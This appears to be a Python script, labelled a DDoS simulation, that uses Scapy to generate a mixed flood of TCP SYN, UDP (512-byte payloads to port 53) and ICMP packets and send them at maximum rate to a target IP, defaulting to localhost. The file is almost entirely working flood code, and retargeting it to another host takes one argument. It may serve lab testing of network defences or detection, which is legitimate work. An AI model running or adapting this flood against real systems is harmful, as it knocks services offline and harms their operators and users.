"""
DDoS Simulation: Mixed Attack
Combines multiple attack vectors simultaneously
"""
from scapy.all import IP, TCP, UDP, ICMP, Raw, send, RandShort
import time
import random

def mixed_attack(target_ip="127.0.0.1", packet_count=900, rate=0):
    """
    Simulate a mixed DDoS attack with TCP, UDP, and ICMP packets
    
    Args:
        target_ip: Target IP address
        packet_count: Total number of packets to send
        rate: Inter-packet delay (0 = maximum speed)
    """
    print(f"[*] Starting Mixed DDoS Attack")
    print(f"[*] Target: {target_ip}")
    print(f"[*] Total Packets: {packet_count}")
    print(f"[*] Attack Mix: TCP SYN (40%), UDP (40%), ICMP (20%)")
    print(f"[*] Rate: {'Maximum' if rate == 0 else f'{rate}s delay'}")
    
    start_time = time.time()
    
    packets = []
    
    # Generate mixed packet types
    for i in range(packet_count):
        rand = random.random()
        
        if rand < 0.4:  # 40% TCP SYN
            pkt = IP(dst=target_ip)/TCP(sport=RandShort(), dport=80, flags="S")
        elif rand < 0.8:  # 40% UDP
            pkt = IP(dst=target_ip)/UDP(sport=RandShort(), dport=53)/Raw(load="X"*512)
        else:  # 20% ICMP
            pkt = IP(dst=target_ip)/ICMP()
        
        packets.append(pkt)
    
    # Send all packets
    send(packets, inter=rate, verbose=0)
    
    elapsed = time.time() - start_time
    print(f"[✓] Mixed Attack completed in {elapsed:.2f} seconds")
    print(f"[✓] Rate: {packet_count/elapsed:.0f} packets/second")

if __name__ == "__main__":
    mixed_attack()
